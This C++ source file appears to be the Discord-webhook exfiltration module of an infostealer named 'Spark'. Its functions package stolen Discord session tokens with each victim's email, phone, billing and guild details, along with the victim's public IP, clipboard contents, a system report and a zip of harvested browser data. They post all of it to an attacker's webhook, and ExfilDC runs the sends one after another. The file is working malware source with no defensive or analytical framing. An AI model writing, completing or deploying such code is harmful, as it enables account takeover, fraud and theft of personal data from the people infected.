#include "discord.h"
#include "report.h"
#include "../net/http.h"
#include "../net/multipart.h"
#include "../config.h"
#include "../utils/str.h"
#include <iostream>

namespace {
const char* kBoundary = "----SparkBoundaryDC1234";
const int kColor = 5814783;

bool DcSendEmbed(const std::string& title, const std::string& desc) {
    std::wstring url = Utf8ToWide(DC_WEBHOOK);
    std::string body = "{\"username\":\"Spark\",\"embeds\":[{\"title\":\""
                     + JsonEscape(TruncUtf8(title, 250, "")) + "\",\"description\":\""
                     + JsonEscape(TruncUtf8(desc, 4000)) + "\",\"color\":"
                     + std::to_string(kColor) + "}]}";
    std::string resp;
    return HttpPostJson(url, body, resp);
}

bool DcSendClipEmbed(const std::string& caption) {
    return DcSendEmbed("Clipboard", caption);
}

static bool DcSendZip(const Package& pkg, const std::string& embedJson) {
    std::wstring url = Utf8ToWide(DC_WEBHOOK);
    std::vector<uint8_t> body;
    if (embedJson.empty()) MpAddJson(body, kBoundary, "{\"username\":\"Spark\"}");
    else MpAddJson(body, kBoundary, "{\"username\":\"Spark\",\"embeds\":[" + embedJson + "]}");
    MpAddFile(body, kBoundary, "files[0]", pkg.zipName, "application/zip",
              pkg.data.data(), pkg.data.size());
    MpEnd(body, kBoundary);
    std::string resp;
    return HttpPostMultipart(url, body, kBoundary, resp);
}
}

static std::string EmbedField(const std::string& name, const std::string& val, bool inl) {
    std::string v = TruncUtf8(val, 1000);
    if (v.empty()) v = "None";
    return "{\"name\":\"" + JsonEscape(name) + "\",\"value\":\"" + JsonEscape(v)
         + "\",\"inline\":" + (inl ? "true" : "false") + "}";
}

static std::string TokenEmbed(const DiscordHit& h, const std::string& pip,
                              const std::string& foot) {
    std::string title = h.username;
    if (!h.id.empty()) title += " (" + h.id + ")";
    std::string av = DiscordAvatarUrl(h);
    std::string e = "{\"author\":{\"name\":\"Discord Session Detected\","
                    "\"icon_url\":\"" + av + "\"},";
    e += "\"title\":\"" + JsonEscape(TruncUtf8(title, 250, "")) + "\",";
    e += "\"description\":\"" + JsonEscape("Token:\n```" + h.token + "```") + "\",";
    e += "\"color\":9109504,";
    e += "\"thumbnail\":{\"url\":\"" + av + "\"},";
    e += "\"fields\":[";
    e += EmbedField("Email:", "```" + h.email + "```", true) + ",";
    e += EmbedField("IP:", "```" + pip + "```", true) + ",";
    e += EmbedField("Phone:", "```" + h.phone + "```", true) + ",";
    e += EmbedField("Badges:", "```" + h.badges + "```", true) + ",";
    e += EmbedField("Nitro Type:", "```" + h.nitro + "```", true) + ",";
    e += EmbedField("Billing:", "```" + h.billing + "```", true) + ",";
    e += EmbedField("HQ Guilds:", h.guilds.empty() ? "None" : h.guilds, false);
    e += "],\"footer\":{\"text\":\"" + JsonEscape(TruncUtf8(foot, 2000, "")) + "\"}}";
    return e;
}

static bool DcSendTokenEmbeds(const std::vector<DiscordHit>& hits, const std::string& pip,
                              const std::string& foot) {
    std::wstring url = Utf8ToWide(DC_WEBHOOK);
    std::string arr;
    if (hits.empty()) {
        arr = "{\"author\":{\"name\":\"Discord Session Detected\","
              "\"icon_url\":\"https://cdn.discordapp.com/embed/avatars/0.png\"},"
              "\"description\":\"No valid token found.\",\"color\":9109504}";
    } else {
        for (size_t i = 0; i < hits.size() && i < 10; i++) {
            if (i > 0) arr += ",";
            arr += TokenEmbed(hits[i], pip, foot);
        }
    }
    std::string payload = "{\"username\":\"Spark\",\"embeds\":[" + arr + "]}";
    std::string resp;
    return HttpPostJson(url, payload, resp);
}

void ExfilDC(const std::string& spark, const std::string& clip,
             const std::vector<Shot>& shots, const std::string& host,
             const std::vector<DiscordHit>& hits, const std::string& pip,
             const std::string& foot, const BrowserOut& brow, const Package& pkg) {
    (void)shots;
    (void)host;
    if (DcSendEmbed("Spark Report", spark)) std::cout << "[dc] spark report sent\n";
    else std::cout << "[dc] report error\n";

    if (DcSendClipEmbed(BuildClip(clip))) std::cout << "[dc] clipboard summary sent\n";
    else std::cout << "[dc] clipboard error\n";

    if (DcSendTokenEmbeds(hits, pip, foot)) std::cout << "[dc] tokens sent\n";
    else std::cout << "[dc] token error\n";

    // Un solo zip final con todo (embed de resumen + adjunto)
    std::string emb = "{\"title\":\"Browsers\",\"description\":\""
                    + JsonEscape(TruncUtf8(brow.summary, 4000)) + "\",\"color\":"
                    + std::to_string(kColor) + "}";
    if (DcSendZip(pkg, emb)) std::cout << "[dc] zip " << pkg.zipName << " sent\n";
    else std::cout << "[dc] zip error\n";
}
